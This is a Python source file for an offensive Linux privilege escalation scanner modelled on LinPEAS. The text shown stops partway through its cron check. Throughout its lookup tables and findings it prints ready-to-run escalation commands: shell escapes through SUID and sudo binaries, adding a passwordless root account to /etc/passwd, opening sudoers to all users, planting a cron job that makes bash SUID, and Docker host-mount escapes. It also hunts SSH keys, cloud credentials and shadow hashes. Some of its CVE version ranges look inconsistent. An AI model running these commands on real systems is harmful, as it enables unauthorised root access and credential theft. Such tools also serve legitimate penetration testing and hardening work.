#!/usr/bin/env python3
"""
KaliPrivEsc - Advanced Linux Privilege Escalation Scanner
LinPEAS-grade accuracy: kernel CVEs, GTFOBins SUID, credential hunting,
service misconfigs, NFS, Docker, capabilities, sudoers, and more.
"""

# Handle prevention commands before importing or starting the legacy scanner.
if __name__ == "__main__":
    import runpy
    import sys
    from pathlib import Path

    if len(sys.argv) != 2 or sys.argv[1].lower() not in {"quick", "full", "creds", "sudo"}:
        guard = Path(__file__).resolve().parent / "prevention" / "kaliprevsec.py"
        if not guard.is_file():
            sys.exit("KaliPrevSec guard missing. Restore the prevention directory.")
        guard_main = runpy.run_path(str(guard))["main"]
        sys.exit(guard_main())


import os, sys, stat, time, pwd, grp, re, json, signal
import subprocess, threading, struct, socket, hashlib
from pathlib import Path
from datetime import datetime
from collections import defaultdict

# ── Colors ──────────────────────────────────────────────────────────────────
R  = "\033[91m"; Y = "\033[93m"; G = "\033[92m"; C = "\033[96m"
B  = "\033[94m"; M = "\033[95m"; W = "\033[97m"
BD = "\033[1m";  DM= "\033[2m";  RS= "\033[0m"
UL = "\033[4m"

CRITICAL="CRITICAL"; HIGH="HIGH"; MEDIUM="MEDIUM"; LOW="LOW"; INFO="INFO"
RISK_COLOR={CRITICAL:R+BD, HIGH:R, MEDIUM:Y, LOW:C, INFO:DM}

findings=[]
findings_lock=threading.Lock()
_printed_categories=set()

def section(title):
    print(f"\n{BD}{C}{'━'*66}{RS}")
    print(f"{BD}{W}  ▶  {title}{RS}")
    print(f"{BD}{C}{'━'*66}{RS}")

def log(level, category, path, detail, exploit=""):
    ts=datetime.now().strftime("%H:%M:%S")
    col=RISK_COLOR.get(level, RS)
    with findings_lock:
        findings.append({"time":ts,"level":level,"category":category,"path":str(path),"detail":detail,"exploit":exploit})
    tag=f"{col}[{level}]{RS}"
    print(f"  {DM}[{ts}]{RS} {tag} {BD}{category}{RS}")
    print(f"         {W}Path   :{RS} {path}")
    print(f"         {W}Detail :{RS} {detail}")
    if exploit:
        print(f"         {R}Exploit:{RS} {exploit}")

def run(cmd, timeout=6):
    try:
        r=subprocess.run(cmd,capture_output=True,text=True,timeout=timeout,shell=isinstance(cmd,str))
        return r.stdout.strip()
    except:
        return ""

def banner():
    print(f"""{BD}{R}
 ██╗  ██╗ █████╗ ██╗     ██╗██████╗ ██████╗ ██╗██╗   ██╗███████╗███████╗ ██████╗
 ██║ ██╔╝██╔══██╗██║     ██║██╔══██╗██╔══██╗██║██║   ██║██╔════╝██╔════╝██╔════╝
 █████╔╝ ███████║██║     ██║██████╔╝██████╔╝██║██║   ██║█████╗  ███████╗██║
 ██╔═██╗ ██╔══██║██║     ██║██╔═══╝ ██╔══██╗██║╚██╗ ██╔╝██╔══╝  ╚════██║██║
 ██║  ██╗██║  ██║███████╗██║██║     ██║  ██║██║ ╚████╔╝ ███████╗███████║╚██████╗
 ╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚═╝╚═╝     ╚═╝  ╚═╝╚═╝  ╚═══╝  ╚══════╝╚══════╝ ╚═════╝{RS}
{BD}{Y}           Advanced Linux PrivEsc Scanner — LinPEAS-Grade Accuracy{RS}
{DM}           github.com/carlospolop/PEASS-ng  |  python rewrite{RS}
""")


# ═══════════════════════════════════════════════════════════════════════════
# SECTION 1 — SYSTEM INFO + KERNEL CVE MATCHING
# ═══════════════════════════════════════════════════════════════════════════
KERNEL_CVES = [
    ((5,8,0),(5,8,17),  "CVE-2021-3493","OverlayFS Ubuntu privesc","https://github.com/briskets/CVE-2021-3493"),
    ((5,0,0),(5,16,20), "CVE-2022-0847", "DirtyPipe — overwrite any file","https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits"),
    ((2,6,22),(3,9,0),  "CVE-2012-0056","mem_write privesc (Mempodipper)","https://git.zx2c4.com/CVE-2012-0056"),
    ((3,4,0),(3,14,5),  "CVE-2014-4014","inode_capable() privesc",""),
    ((4,4,0),(4,13,9),  "CVE-2017-16995","eBPF map privesc","https://github.com/jannh/ebpf-bug"),
    ((2,6,17),(2,6,36), "CVE-2010-3081","compat_alloc_user_space",""),
    ((4,3,0),(4,8,3),   "CVE-2016-5195","DirtyCoW — write to read-only mapping","https://github.com/dirtycow/dirtycow.github.io"),
    ((5,1,0),(5,12,3),  "CVE-2021-31440","eBPF integer overflow",""),
    ((4,4,0),(4,15,18), "CVE-2018-5333","rds_atomic_free_op",""),
    ((5,10,0),(5,10,65),"CVE-2021-41073","io_uring type confusion",""),
    ((2,6,39),(3,2,1),  "CVE-2012-0056","Mempodipper",""),
    ((4,0,0),(4,20,17), "CVE-2019-13272","PTRACE_TRACEME pkexec privesc",""),
]

def parse_kernel(ver_str):
    m=re.search(r'(\d+)\.(\d+)\.(\d+)',ver_str)
    if m: return tuple(int(x) for x in m.groups())
    return (0,0,0)

def check_kernel():
    section("SYSTEM INFORMATION & KERNEL EXPLOITS")
    uname=run("uname -a")
    ver_file=run("cat /proc/version")
    os_rel=run("cat /etc/os-release")
    sudo_ver=run("sudo --version 2>/dev/null | head -1")
    print(f"  {G}Kernel :{RS} {uname}")
    print(f"  {G}OS     :{RS} {os_rel.splitlines()[0] if os_rel else 'unknown'}")
    print(f"  {G}Sudo   :{RS} {sudo_ver}")
    kver=parse_kernel(uname)
    for (lo,hi,cve,desc,ref) in KERNEL_CVES:
        if lo<=kver<hi:
            log(CRITICAL,"KERNEL-CVE","kernel "+".".join(map(str,kver)),
                f"{cve} — {desc}",
                f"PoC: {ref}" if ref else "Search exploit-db for PoC")
    # sudo CVEs
    sv_match=re.search(r'(\d+)\.(\d+)\.(\d+)',sudo_ver)
    if sv_match:
        sv=tuple(int(x) for x in sv_match.groups())
        if sv<(1,8,28):
            log(CRITICAL,"SUDO-CVE","sudo "+sudo_ver,
                "CVE-2019-14287: sudo -u#-1 bypasses user restriction",
                "sudo -u#-1 /bin/bash")
        if sv<(1,9,5,2) or (sv>=(1,8,0) and sv<(1,8,31,3)):
            log(CRITICAL,"SUDO-CVE","sudo "+sudo_ver,
                "CVE-2021-3156 Baron Samedit: heap overflow → root",
                "https://github.com/blasty/CVE-2021-3156")
    # pkexec
    pk=run("pkexec --version 2>/dev/null")
    if pk:
        print(f"  {G}Pkexec :{RS} {pk}")
        log(HIGH,"PKEXEC","pkexec","CVE-2021-4034 PwnKit: pkexec privesc (all versions < 0.120)",
            "https://github.com/ly4k/PwnKit")


# ═══════════════════════════════════════════════════════════════════════════
# SECTION 2 — SUID/SGID with GTFOBins mapping
# ═══════════════════════════════════════════════════════════════════════════
GTFOBINS_SUID = {
    "bash":     "bash -p",
    "sh":       "sh -p",
    "dash":     "dash -p",
    "zsh":      "zsh -p",
    "find":     "find . -exec /bin/sh -p \\; -quit",
    "vim":      "vim -c ':lua os.execute(\"/bin/sh\")'",
    "vi":       "vi -c ':!sh' -c ':visual'",
    "nano":     "nano → ^R^X → reset; sh 1>&0 2>&0",
    "less":     "less /etc/passwd → !/bin/sh",
    "more":     "more /etc/passwd → !/bin/sh",
    "man":      "man man → !/bin/sh",
    "awk":      "awk 'BEGIN {system(\"/bin/sh\")}'",
    "nmap":     "nmap --interactive → !sh  (old versions)",
    "python":   "python -c 'import os;os.execl(\"/bin/sh\",\"sh\",\"-p\")'",
    "python2":  "python2 -c 'import os;os.execl(\"/bin/sh\",\"sh\",\"-p\")'",
    "python3":  "python3 -c 'import os;os.execl(\"/bin/sh\",\"sh\",\"-p\")'",
    "perl":     "perl -e 'exec \"/bin/sh\";'",
    "ruby":     "ruby -e 'exec \"/bin/sh\"'",
    "lua":      "lua -e 'os.execute(\"/bin/sh\")'",
    "env":      "env /bin/sh -p",
    "tee":      "echo 'user::0:0::/:/bin/sh' | tee -a /etc/passwd",
    "cp":       "cp /bin/sh /tmp/sh && chmod +s /tmp/sh && /tmp/sh -p",
    "mv":       "mv /tmp/evil /usr/local/bin/target",
    "dd":       "echo 'user::0:0::/:/bin/sh' | dd of=/etc/passwd bs=1 seek=$(wc -c < /etc/passwd)",
    "cat":      "cat /etc/shadow",
    "head":     "head -n 5 /etc/shadow",
    "tail":     "tail /etc/shadow",
    "cut":      "cut -d: -f1 /etc/shadow",
    "sort":     "sort /etc/shadow",
    "grep":     "grep '' /etc/shadow",
    "xxd":      "xxd /etc/shadow | xxd -r",
    "base64":   "base64 /etc/shadow | base64 -d",
    "tar":      "tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh",
    "zip":      "zip /tmp/z.zip /etc/passwd -T --unzip-command='sh -c /bin/sh'",
    "unzip":    "unzip -p /tmp/z.zip | /bin/sh",
    "curl":     "curl file:///etc/shadow",
    "wget":     "wget -O - file:///etc/shadow",
    "git":      "git -p help config → !/bin/sh",
    "strace":   "strace -o /dev/null /bin/sh -p",
    "ltrace":   "ltrace -b -L /bin/sh -p",
    "gdb":      "gdb -nx -ex '!sh' -ex quit",
    "node":     "node -e 'require(\"child_process\").spawn(\"/bin/sh\",[\"-p\"],{stdio:[0,1,2]})'",
    "php":      "php -r 'pcntl_exec(\"/bin/sh\",[\"-p\"]);'",
    "ftp":      "ftp → !/bin/sh",
    "ssh":      "ssh -o ProxyCommand=';sh 0<&2 1>&2' x",
    "screen":   "screen -D -m -L /bin/sh",
    "tmux":     "tmux → :new-window sh -p",
    "socat":    "socat stdin exec:/bin/sh,pty,stderr,setsid,sigint,sane",
    "setuid":   "setuid(0) then execve /bin/bash",
    "taskset":  "taskset 1 /bin/sh -p",
    "pstree":   "pstree -a 2>/dev/null",
    "mount":    "mount -o bind /bin/bash /bin/mount && mount -p",
    "journalctl":"journalctl → !/bin/sh",
    "systemctl":"systemctl → !/bin/sh",
    "apt":      "apt-get changelog apt → !/bin/sh",
    "apt-get":  "apt-get update -o APT::Update::Pre-Invoke::='/bin/sh'",
    "pip":      "pip install /tmp/evil_pkg",
    "pip3":     "pip3 install /tmp/evil_pkg",
}

KNOWN_SAFE_SUID={
    "/usr/bin/sudo","/usr/bin/su","/usr/bin/passwd","/usr/bin/gpasswd",
    "/usr/bin/newgrp","/usr/bin/chsh","/usr/bin/chfn","/usr/bin/mount",
    "/usr/bin/umount","/bin/ping","/usr/bin/pkexec",
    "/usr/lib/openssh/ssh-keysign","/usr/bin/fusermount",
    "/usr/bin/fusermount3","/usr/lib/polkit-1/polkit-agent-helper-1",
}

def check_suid_sgid(path):
    try:
        s=os.stat(path)
        mode=s.st_mode
        bits=[]
        if mode&stat.S_ISUID: bits.append("SUID")
        if mode&stat.S_ISGID: bits.append("SGID")
        if not bits: return
        try: owner=pwd.getpwuid(s.st_uid).pw_name
        except: owner=str(s.st_uid)
        name=os.path.basename(path)
        exploit=GTFOBINS_SUID.get(name,"")
        if path in KNOWN_SAFE_SUID and not exploit:
            return
        if owner=="root":
            level=CRITICAL if exploit else HIGH
        else:
            level=MEDIUM
        log(level,"SUID/SGID",path,
            f"Bits:{'+'.join(bits)} Owner:{owner} Perms:{oct(mode)[-4:]}",
            exploit)
    except: pass

def scan_suid_all():
    section("SUID / SGID BINARIES (GTFOBins mapped)")
    found=[]
    for dirpath,_,files in os.walk("/",followlinks=False,onerror=lambda e:None):
        if any(dirpath.startswith(s) for s in ("/proc","/sys","/dev","/run")):
            continue
        for f in files:
            fp=os.path.join(dirpath,f)
            try:
                s=os.lstat(fp)
                if s.st_mode&(stat.S_ISUID|stat.S_ISGID):
                    found.append(fp)
            except: pass
    for fp in found:
        check_suid_sgid(fp)


# ═══════════════════════════════════════════════════════════════════════════
# SECTION 3 — CAPABILITIES with GTFOBins
# ═══════════════════════════════════════════════════════════════════════════
CAP_EXPLOITS={
    "cap_setuid":   (CRITICAL,"setUID to 0 — direct root","python3 -c 'import os; os.setuid(0); os.system(\"/bin/bash\")'"),
    "cap_setgid":   (HIGH,   "setGID to 0","similar to cap_setuid but for GID"),
    "cap_net_raw":  (HIGH,   "raw socket sniffing — ARP/ICMP poisoning","tcpdump or scapy to capture credentials"),
    "cap_net_bind_service":(MEDIUM,"bind ports < 1024","listen on privileged ports"),
    "cap_dac_override":(CRITICAL,"bypass DAC read/write/exec checks","read /etc/shadow directly"),
    "cap_dac_read_search":(CRITICAL,"bypass DAC read/search checks","read /etc/shadow"),
    "cap_chown":    (HIGH,   "change file ownership","chown self /etc/shadow"),
    "cap_fowner":   (HIGH,   "bypass permission checks for owned files","chmod 777 /etc/shadow"),
    "cap_sys_admin":(CRITICAL,"almost root — mount namespaces etc","too many to list"),
    "cap_sys_ptrace":(CRITICAL,"ptrace any process — inject shellcode","inject into root process"),
    "cap_sys_module":(CRITICAL,"load kernel modules","load rootkit module"),
    "cap_mknod":    (MEDIUM, "create device files","mknod /tmp/mem c 1 1"),
    "cap_net_admin":(MEDIUM, "network config changes","ARP cache poisoning"),
    "cap_ipc_lock": (LOW,    "lock memory pages",""),
    "cap_audit_write":(LOW,  "write to audit log",""),
    "cap_sys_chroot":(MEDIUM,"chroot without root","container escape"),
    "cap_kill":     (LOW,    "send signals to any process","kill -9 root processes"),
    "=ep":          (CRITICAL,"ALL capabilities (empty=all effective permitted)","full root equivalent"),
}

def check_capabilities_all():
    section("FILE CAPABILITIES")
    out=run("getcap -r / 2>/dev/null")
    if not out:
        print(f"  {DM}(getcap not found or no capabilities set){RS}")
        return
    for line in out.splitlines():
        if not line.strip(): continue
        path=line.split()[0]
        caps_str=line
        for cap,( level,desc,exploit) in CAP_EXPLOITS.items():
            if cap in caps_str:
                log(level,f"CAPABILITY:{cap}",path,f"{desc} | {caps_str}",exploit)
                break
        else:
            log(MEDIUM,"CAPABILITY",path,f"Non-standard capability: {caps_str}","")

# ═══════════════════════════════════════════════════════════════════════════
# SECTION 4 — SUDO RULES — deep analysis
# ═══════════════════════════════════════════════════════════════════════════
SUDO_GTFO={
    "find":     "sudo find . -exec /bin/sh \\; -quit",
    "vim":      "sudo vim -c ':!sh'",
    "vi":       "sudo vi -c ':!sh'",
    "nano":     "sudo nano → ^R^X → reset; sh 1>&0 2>&0",
    "less":     "sudo less /etc/passwd → !/bin/sh",
    "more":     "sudo more /etc/passwd → !/bin/sh",
    "man":      "sudo man man → !/bin/sh",
    "awk":      "sudo awk 'BEGIN {system(\"/bin/sh\")}'",
    "nmap":     "sudo nmap --interactive → !sh",
    "python":   "sudo python -c 'import pty;pty.spawn(\"/bin/bash\")'",
    "python3":  "sudo python3 -c 'import pty;pty.spawn(\"/bin/bash\")'",
    "perl":     "sudo perl -e 'exec \"/bin/bash\"'",
    "ruby":     "sudo ruby -e 'exec \"/bin/bash\"'",
    "lua":      "sudo lua -e 'os.execute(\"/bin/bash\")'",
    "env":      "sudo env /bin/bash",
    "tee":      "echo 'root2::0:0::/:/bin/bash' | sudo tee -a /etc/passwd",
    "cp":       "sudo cp /bin/bash /tmp/bash && sudo chmod +s /tmp/bash && /tmp/bash -p",
    "dd":       "echo 'root2::0:0::/:/bin/bash' | sudo dd of=/etc/passwd",
    "cat":      "sudo cat /etc/shadow",
    "bash":     "sudo bash",
    "sh":       "sudo sh",
    "git":      "sudo git -p help config → !/bin/sh",
    "tar":      "sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh",
    "zip":      "sudo zip /tmp/z /etc/hosts -T --unzip-command='sh -c /bin/sh'",
    "apt":      "sudo apt-get update -o APT::Update::Pre-Invoke::='/bin/sh'",
    "apt-get":  "sudo apt-get update -o APT::Update::Pre-Invoke::='/bin/sh'",
    "pip":      "TF=$(mktemp -d) && echo 'import os;os.system(\"/bin/bash\")' > $TF/setup.py && sudo pip install $TF",
    "pip3":     "TF=$(mktemp -d) && echo 'import os;os.system(\"/bin/bash\")' > $TF/setup.py && sudo pip3 install $TF",
    "node":     "sudo node -e 'require(\"child_process\").spawn(\"/bin/bash\",[],{stdio:[0,1,2]})'",
    "php":      "sudo php -r 'system(\"/bin/bash\");'",
    "ruby":     "sudo ruby -e 'exec \"/bin/bash\"'",
    "journalctl":"sudo journalctl → !/bin/bash",
    "systemctl":"sudo systemctl → !/bin/bash  (or: sudo systemctl edit --force --full foo.service → ExecStart=/bin/bash)",
    "screen":   "sudo screen -D -m -L /bin/bash",
    "tcpdump":  "sudo tcpdump -ln -i any -w /tmp/cap -W 1 -G 1; tcpdump -r /tmp/cap",
    "strace":   "sudo strace -o /dev/null /bin/bash",
    "ftp":      "sudo ftp → !/bin/bash",
    "socat":    "sudo socat stdin exec:/bin/bash,pty,stderr",
    "gdb":      "sudo gdb -nx -ex '!bash' -ex quit",
    "rsync":    "sudo rsync -e 'sh -p -c \"sh 0<&2 1>&2\"' 127.0.0.1:/dev/null",
    "sed":      "sudo sed -n '1e exec sh 1>&0' /etc/hosts",
    "base64":   "sudo base64 /etc/shadow | base64 -d",
    "curl":     "sudo curl file:///etc/shadow",
    "wget":     "sudo wget -O - file:///etc/shadow",
    "docker":   "sudo docker run -v /:/mnt --rm -it alpine chroot /mnt sh",
    "kubectl":  "sudo kubectl exec -it $(kubectl get pods -o name|head -1) -- /bin/bash",
    "mysql":    "sudo mysql -e '\\! /bin/sh'",
    "ssh":      "sudo ssh -o ProxyCommand=';bash 0<&2 1>&2' x",
}

def check_sudo():
    section("SUDO RULES & MISCONFIGURATIONS")
    out=run("sudo -l 2>/dev/null")
    if not out:
        print(f"  {DM}sudo -l returned nothing (password required or not in sudoers){RS}")
    else:
        print(f"  {G}[sudo -l output]{RS}\n{DM}{out}{RS}\n")
        if "NOPASSWD" in out:
            log(HIGH,"SUDO-NOPASSWD","sudoers","NOPASSWD rules found — no password needed for sudo","See entries above")
        if "(ALL)" in out and "NOPASSWD" in out:
            log(CRITICAL,"SUDO-ALL-NOPASSWD","sudoers","Full root without password!","sudo /bin/bash")
        if "(ALL : ALL)" in out or "(ALL:ALL)" in out:
            log(CRITICAL,"SUDO-ALL","sudoers","User has (ALL:ALL) sudo access","sudo bash")
        # Check each sudoable binary
        for binary,exploit in SUDO_GTFO.items():
            pattern=re.compile(rf'\b{re.escape(binary)}\b')
            if pattern.search(out):
                log(CRITICAL,"SUDO-GTFOBINS",f"sudo {binary}",
                    f"GTFOBins exploit available for sudo {binary}",exploit)
        # LD_PRELOAD env kept
        if "env_keep" in out and "LD_PRELOAD" in out:
            log(CRITICAL,"SUDO-LD_PRELOAD","sudoers",
                "LD_PRELOAD kept across sudo — shared library injection",
                "gcc -fPIC -shared -o /tmp/evil.so evil.c && sudo LD_PRELOAD=/tmp/evil.so <cmd>")
        if "env_keep" in out and "PYTHONPATH" in out:
            log(HIGH,"SUDO-PYTHONPATH","sudoers",
                "PYTHONPATH kept — Python module hijack via sudo","")

    # sudoers file permissions
    for sf in ["/etc/sudoers"]+list(Path("/etc/sudoers.d").glob("*") if Path("/etc/sudoers.d").exists() else []):
        try:
            s=os.stat(sf)
            if s.st_mode&(stat.S_IWGRP|stat.S_IWOTH):
                log(CRITICAL,"SUDOERS-WRITABLE",str(sf),
                    f"sudoers writable! {oct(s.st_mode)[-4:]}",
                    f"echo 'ALL ALL=(ALL) NOPASSWD:ALL' >> {sf}")
        except: pass


# ═══════════════════════════════════════════════════════════════════════════
# SECTION 5 — CREDENTIAL HUNTING
# ═══════════════════════════════════════════════════════════════════════════
CRED_PATTERNS=[
    (CRITICAL,"password in file",   re.compile(rb'password\s*[=:]\s*\S+',re.I)),
    (CRITICAL,"passwd= in url",     re.compile(rb'passwd=[^\s&"\']+',re.I)),
    (CRITICAL,"private key header", re.compile(rb'-----BEGIN (RSA|DSA|EC|OPENSSH|PGP) PRIVATE KEY',re.I)),
    (HIGH,    "AWS key",            re.compile(rb'AKIA[0-9A-Z]{16}',re.I)),
    (HIGH,    "AWS secret",         re.compile(rb'aws_secret_access_key\s*=\s*\S+',re.I)),
    (HIGH,    "token/secret",       re.compile(rb'(api_key|api_token|secret_key|auth_token)\s*[=:]\s*\S+',re.I)),
    (HIGH,    "DB connection string",re.compile(rb'(mysql|postgres|mongodb|redis)://[^\s"\']+',re.I)),
    (HIGH,    "smtp credentials",   re.compile(rb'smtp.*password|mail.*password',re.I)),
    (MEDIUM,  "username",           re.compile(rb'username\s*[=:]\s*\S+',re.I)),
    (MEDIUM,  "base64 encoded",     re.compile(rb'Authorization:\s*Basic\s+[A-Za-z0-9+/=]{20,}',re.I)),
]

CRED_FILE_LOCATIONS=[
    "~/.bash_history","~/.zsh_history","~/.sh_history","~/.fish_history",
    "~/.mysql_history","~/.psql_history","~/.python_history","~/.lesshst",
    "~/.ssh/id_rsa","~/.ssh/id_dsa","~/.ssh/id_ecdsa","~/.ssh/id_ed25519",
    "~/.ssh/authorized_keys","~/.ssh/known_hosts","~/.ssh/config",
    "~/.gitconfig","~/.git-credentials","~/.netrc","~/.gnupg",
    "~/.aws/credentials","~/.aws/config","~/.config/gcloud/credentials.db",
    "~/.docker/config.json","~/.kube/config",
    "/etc/passwd","/etc/shadow","/etc/group",
    "/etc/mysql/my.cnf","/etc/mysql/debian.cnf",
    "/etc/postgresql/*/*/pg_hba.conf",
    "/var/www/html/wp-config.php","/var/www/html/config.php",
    "/var/www/html/.env",
    "/opt/tomcat/conf/tomcat-users.xml",
    "/etc/fstab","/etc/exports",
    "/proc/*/environ",
]

INTERESTING_DIRS=[
    "/var/www","/opt","/srv","/home",
    "/var/backups","/var/log","/tmp","/dev/shm",
]

def hunt_creds_in_file(path):
    try:
        p=Path(path)
        if not p.exists() or not p.is_file(): return
        size=p.stat().st_size
        if size==0 or size>5*1024*1024: return
        data=p.read_bytes()
        for level,name,pat in CRED_PATTERNS:
            m=pat.search(data)
            if m:
                snippet=m.group(0)[:80].decode(errors='replace')
                log(level,f"CRED:{name}",str(path),f"Match: {snippet}","")
                return
    except: pass

def check_shadow_readable():
    section("SENSITIVE FILE PERMISSIONS & CREDENTIALS")
    # /etc/shadow readable?
    try:
        with open("/etc/shadow","r") as f:
            data=f.read()
        log(CRITICAL,"/etc/shadow READABLE","/etc/shadow",
            "Shadow file is readable — extract hashes for cracking",
            "cat /etc/shadow | awk -F: '$2!~/^[!*]/ {print $1\":\"$2}' > hashes.txt && hashcat hashes.txt wordlist")
        # Check for empty passwords
        for line in data.splitlines():
            parts=line.split(":")
            if len(parts)>1 and parts[1] in ("","::"):
                log(CRITICAL,"EMPTY PASSWORD","/etc/shadow",
                    f"User '{parts[0]}' has NO password!",f"su {parts[0]}")
    except: pass

    # /etc/passwd writable?
    try:
        if os.access("/etc/passwd",os.W_OK):
            log(CRITICAL,"/etc/passwd WRITABLE","/etc/passwd",
                "Can write to /etc/passwd — add new root user",
                "echo 'hacker::0:0::/:/bin/bash' >> /etc/passwd && su hacker")
    except: pass

    # /etc/sudoers writable handled above
    for f in ["/etc/crontab","/etc/hosts"]:
        try:
            if os.access(f,os.W_OK):
                log(HIGH,f"{f} WRITABLE",f,f"Can modify {f}","")
        except: pass

def check_cred_files():
    print(f"\n{BD}[*] Scanning known credential locations...{RS}")
    import glob
    for pattern in CRED_FILE_LOCATIONS:
        expanded=glob.glob(os.path.expanduser(pattern))
        for path in expanded:
            hunt_creds_in_file(path)

def check_env_creds():
    print(f"\n{BD}[*] Checking environment variables for secrets...{RS}")
    env_str="\n".join(f"{k}={v}" for k,v in os.environ.items())
    for level,name,pat in CRED_PATTERNS:
        m=pat.search(env_str.encode())
        if m:
            log(level,f"ENV-CRED:{name}","environment",
                f"Sensitive value in env: {m.group(0)[:80].decode(errors='replace')}","")

def check_history():
    print(f"\n{BD}[*] Checking shell history files...{RS}")
    home=Path.home()
    for hf in [".bash_history",".zsh_history",".sh_history",".fish_history",
               ".mysql_history",".python_history"]:
        hpath=home/hf
        if hpath.exists():
            try:
                lines=hpath.read_text(errors='replace').splitlines()
                for line in lines:
                    lline=line.lower()
                    if any(k in lline for k in ['password','passwd','secret','token',
                                                 'sudo','su ','ssh ','mysql ','psql ']):
                        log(MEDIUM,"HISTORY-SENSITIVE",str(hpath),
                            f"Sensitive command in history: {line[:100]}","")
            except: pass


# ═══════════════════════════════════════════════════════════════════════════
# SECTION 6 — GROUP MEMBERSHIP EXPLOITS
# ═══════════════════════════════════════════════════════════════════════════
DANGEROUS_GROUPS={
    "docker":   (CRITICAL,"Docker group → mount host FS as root",
                 "docker run -v /:/mnt --rm -it alpine chroot /mnt sh"),
    "lxd":      (CRITICAL,"LXD group → container escape to root",
                 "https://www.hackingarticles.in/lxd-privilege-escalation/"),
    "disk":     (CRITICAL,"disk group → raw disk read (debugfs /dev/sda1)",
                 "debugfs /dev/sda1 → cat /etc/shadow"),
    "adm":      (HIGH,    "adm group → read /var/log/* including auth.log",
                 "grep -i password /var/log/auth.log"),
    "shadow":   (CRITICAL,"shadow group → read /etc/shadow",
                 "cat /etc/shadow"),
    "sudo":     (HIGH,    "sudo group member","sudo -l"),
    "wheel":    (HIGH,    "wheel group member","sudo -l"),
    "video":    (MEDIUM,  "video group → access framebuffer /dev/fb0","cat /dev/fb0 > screenshot.raw"),
    "audio":    (LOW,     "audio group → record microphone",""),
    "plugdev":  (LOW,     "plugdev → removable media",""),
    "netdev":   (LOW,     "netdev → network interface control",""),
    "kvm":      (HIGH,    "kvm group → access /dev/kvm (VM escape)",""),
    "wireshark":(MEDIUM,  "wireshark group → capture network traffic",""),
    "staff":    (MEDIUM,  "staff group → write to /usr/local","plant binary in PATH"),
    "floppy":   (LOW,     "floppy → /dev/fd*",""),
    "cdrom":    (LOW,     "cdrom → /dev/cdrom",""),
    "tape":     (LOW,     "tape → /dev/st*",""),
    "mysql":    (HIGH,    "mysql group → read mysql data files",""),
    "postgres": (HIGH,    "postgres group → psql as postgres user",""),
    "ssl-cert": (HIGH,    "ssl-cert → read SSL private keys",""),
    "crontab":  (MEDIUM,  "crontab → read/modify crontabs",""),
}

def check_groups():
    section("GROUP MEMBERSHIP PRIVILEGE ESCALATION")
    try:
        user=pwd.getpwuid(os.getuid())
        groups=[g.gr_name for g in grp.getgrall() if user.pw_name in g.gr_mem]
        groups_by_id=[grp.getgrgid(gid).gr_name for gid in os.getgroups()]
        all_groups=set(groups+groups_by_id)
        print(f"  {G}Current user:{RS} {user.pw_name} (uid={os.getuid()},gid={os.getgid()})")
        print(f"  {G}Groups      :{RS} {', '.join(sorted(all_groups))}\n")
        for gname,(level,desc,exploit) in DANGEROUS_GROUPS.items():
            if gname in all_groups:
                log(level,f"GROUP:{gname}",f"member of '{gname}'",desc,exploit)
    except Exception as e:
        print(f"  {R}Error checking groups: {e}{RS}")

# ═══════════════════════════════════════════════════════════════════════════
# SECTION 7 — NFS, DOCKER, CRON, SERVICES
# ═══════════════════════════════════════════════════════════════════════════
def check_nfs():
    section("NFS MISCONFIGURATION")
    exports=run("cat /etc/exports 2>/dev/null")
    if not exports:
        print(f"  {DM}/etc/exports not found or empty{RS}")
        return
    print(f"  {G}Exports:{RS}\n{DM}{exports}{RS}\n")
    for line in exports.splitlines():
        line=line.strip()
        if line.startswith("#") or not line: continue
        if "no_root_squash" in line:
            share=line.split()[0]
            log(CRITICAL,"NFS-no_root_squash",share,
                "no_root_squash allows remote root to write as root",
                "Mount share: mount -t nfs <host>:"+share+" /mnt && cp /bin/bash /mnt && chmod +s /mnt/bash")
        if "no_all_squash" in line:
            log(HIGH,"NFS-no_all_squash",line,"no_all_squash — uid mapping not enforced","")
        if "insecure" in line:
            log(MEDIUM,"NFS-insecure",line,"NFS exported insecurely (port>1024 allowed)","")

def check_docker_escape():
    section("DOCKER / CONTAINER ESCAPE")
    # Are we inside a container?
    in_docker=Path("/.dockerenv").exists() or run("cat /proc/1/cgroup 2>/dev/null | grep docker")
    in_lxc=bool(run("cat /proc/1/cgroup 2>/dev/null | grep lxc"))
    if in_docker:
        print(f"  {Y}[!] Running INSIDE a Docker container{RS}")
        # Check privileged mode
        status=run("cat /proc/self/status 2>/dev/null | grep CapEff")
        if status:
            cap_hex=status.split()[-1]
            try:
                if int(cap_hex,16)==0x3fffffffff:
                    log(CRITICAL,"DOCKER-PRIVILEGED","container",
                        "Container runs in privileged mode — full host access",
                        "mount /dev/sda1 /mnt && chroot /mnt bash")
            except: pass
        # Writable docker socket from inside
        if os.path.exists("/var/run/docker.sock"):
            log(CRITICAL,"DOCKER-SOCK-INSIDE","/var/run/docker.sock",
                "Docker socket accessible from inside container",
                "docker run -v /:/mnt --rm -it alpine chroot /mnt sh")
    # Docker socket accessible on host
    if os.path.exists("/var/run/docker.sock"):
        try:
            s=os.stat("/var/run/docker.sock")
            if s.st_mode&(stat.S_IWGRP|stat.S_IWOTH) or os.access("/var/run/docker.sock",os.W_OK):
                log(CRITICAL,"DOCKER-SOCK","/var/run/docker.sock",
                    "Docker socket writable — spawn privileged container for host root",
                    "docker run -v /:/mnt --rm -it alpine chroot /mnt sh")
        except: pass
    if in_lxc:
        print(f"  {Y}[!] Running INSIDE an LXC container{RS}")

def check_cron():
    section("CRON JOBS & WRITABLE SCRIPTS")
    cron_files=["/etc/crontab"]
    for d in ["/etc/cron.d","/etc/cron.daily","/etc/cron.hourly","/etc/cron.weekly","/etc/cron.monthly"]:
        try:
            if Path(d).exists():
                cron_files+=list(str(p) for p in Path(d).iterdir())
        except PermissionError:
            pass
    try:
        if Path("/var/spool/cron/crontabs").exists():
            cron_files+=list(str(p) for p in Path("/var/spool/cron/crontabs").iterdir())
    except PermissionError:
        print(f"  {DM}[!] /var/spool/cron/crontabs — permission denied (run with sudo for full cron scan){RS}")

    for cf in cron_files:
        try:
            s=os.stat(cf)
            if s.st_mode&stat.S_IWOTH:
                log(CRITICAL,"CRON-WRITABLE",cf,f"Cron file world-writable {oct(s.st_mode)[-4:]}",
                    f"echo '* * * * * root chmod +s /bin/bash' >> {cf}")
            # Parse script paths in cron
            try:
                text=Path(cf).read_text(errors='replace')
                for line in text.splitlines():
                    if line.startswith("#"): continue
